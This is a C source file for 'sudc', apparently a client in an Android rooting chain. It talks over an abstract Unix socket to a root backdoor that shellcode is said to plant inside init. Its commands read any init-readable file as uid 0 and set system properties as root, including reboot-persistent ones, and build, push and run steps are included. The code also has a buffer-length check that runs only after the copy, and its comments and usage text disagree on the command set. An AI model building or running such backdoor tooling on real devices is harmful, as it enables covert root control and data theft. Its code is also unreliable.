/* sudc — su-daemon client (anomia r19).
 * Connects to the root service the r33 shellcode runs inside init (abstract namespace @anomia),
 * sends one command, prints the reply. Runs in the shell domain; the policy
 * grants shell->init unix_stream_socket connectto (measured from the phone's
 * own policy with setools).
 *
 * Commands (v1):
 *   I            identity reply from the daemon ("uid=0 (init) anomia-sud r19")
 *   M<name>      create /dev/<name> — root action proof, visible to `adb shell ls /dev`
 *
 * Build: clang --target=aarch64-linux-android29 -static -O2 sudc.c -o sudc
 * Push:  adb push sudc /data/local/tmp/ && adb shell chmod 755 /data/local/tmp/sudc
 * Run:   adb shell /data/local/tmp/sudc I
 */
#include <sys/socket.h>
#include <sys/un.h>
#include <stddef.h>
#include <unistd.h>
#include <stdio.h>
#include <string.h>

int main(int argc, char **argv) {
    if (argc < 2) {
        fprintf(stderr, "usage: sudc <cmd>\n  I              daemon identity\n  C<path>        READ ANY init-readable file as uid 0 (streams to stdout)\n  P<name>=<val>  set a property as root (persist.* SURVIVES reboot)\n");
        return 2;
    }
    int fd = socket(AF_UNIX, SOCK_STREAM, 0);
    if (fd < 0) { perror("socket"); return 1; }
    struct sockaddr_un a;
    memset(&a, 0, sizeof(a));
    a.sun_family = AF_UNIX;
    a.sun_path[0] = '\0';   /* abstract namespace: no node, no label checks */
    strcpy(a.sun_path + 1, "anomia");
    socklen_t alen = (socklen_t)(offsetof(struct sockaddr_un, sun_path) + 1 + strlen("anomia"));
    if (connect(fd, (struct sockaddr *)&a, alen) < 0) {
        perror("connect @anomia (abstract; is the daemon live? run the ritual)");
        return 1;
    }
    char buf[512];
    memset(buf, 0, sizeof(buf));
    if (argv[1][0] == 'P') {
        char *eq = strchr(argv[1] + 1, '=');
        if (!eq) { fprintf(stderr, "P needs name=value\n"); return 2; }
        *eq = 0;
        const char *name = argv[1] + 1, *value = eq + 1;
        uint32_t cmd = 2;              /* PROP_MSG_SETPROP2 (AOSP sources) */
        uint32_t nl = (uint32_t)strlen(name), vl = (uint32_t)strlen(value);
        uint32_t off = 0;
        memcpy(buf + off, &cmd, 4); off += 4;
        memcpy(buf + off, &nl, 4); off += 4;
        memcpy(buf + off, name, nl); off += nl;
        memcpy(buf + off, &vl, 4); off += 4;
        memcpy(buf + off, value, vl); off += vl;
        memset(buf + off, 0, sizeof(buf) - off);
        if (nl >= 92 || vl >= 92) { fprintf(stderr, "name/value too long\n"); return 2; }
    } else {
        strncpy(buf, argv[1], 254);
    }
    if (write(fd, buf, 256) != 256) { perror("write"); return 1; }
    long total = 0;
    int n;
    if (argv[1][0] == 'P') {
        /* the property service's verdict: 4 raw bytes, 0 = accepted */
        n = (int)read(fd, buf, 4);
        if (n == 4 && memcmp(buf, "ERR\n", 4) == 0)
            printf("malformed request (daemon rejected the payload)\n");
        else if (n == 4) {
            unsigned v = (unsigned char)buf[0] | ((unsigned char)buf[1] << 8)
                       | ((unsigned char)buf[2] << 16) | ((unsigned char)buf[3] << 24);
            if (v == 0) printf("property set ACCEPTED (result 0)\n");
            else if (v > 0x7FFFFFFF) {   /* negative errno from the service */
                int e = (int)v;
                printf("service errno %d  (%s)\n", e,
                    e == -13 ? "EACCES - the law blocked it"
                  : e == -22 ? "EINVAL - malformed message (engine bug, report)"
                  : e == -111 ? "ECONNREFUSED - door not answering"
                  : "see errno tables");
            }
            else printf("service code %u  (%s)\n", v,
                v == 4 ? "READ_CMD error"
              : v == 8 ? "READ_DATA error"
              : v == 11 ? "READ-ONLY property (ro.)"
              : v == 16 ? "INVALID NAME"
              : v == 20 ? "INVALID VALUE"
              : v == 24 ? "PERMISSION DENIED - the law blocked it"
              : v == 30 ? "INVALID CMD"
              : v == 33 ? "CONTROL MESSAGE refused"
              : v == 36 ? "SET FAILED"
              : "see AOSP prop error table");
        } else printf("(no verdict — connection closed early)\n");
    } else {
        while ((n = (int)read(fd, buf, sizeof(buf))) > 0) {
            fwrite(buf, 1, (size_t)n, stdout);
            total += n;
        }
        if (total == 0) printf("(no reply — daemon accepted but wrote nothing)\n");
        else if (isatty(1)) printf("\n");
    }
    close(fd);
    return 0;
}
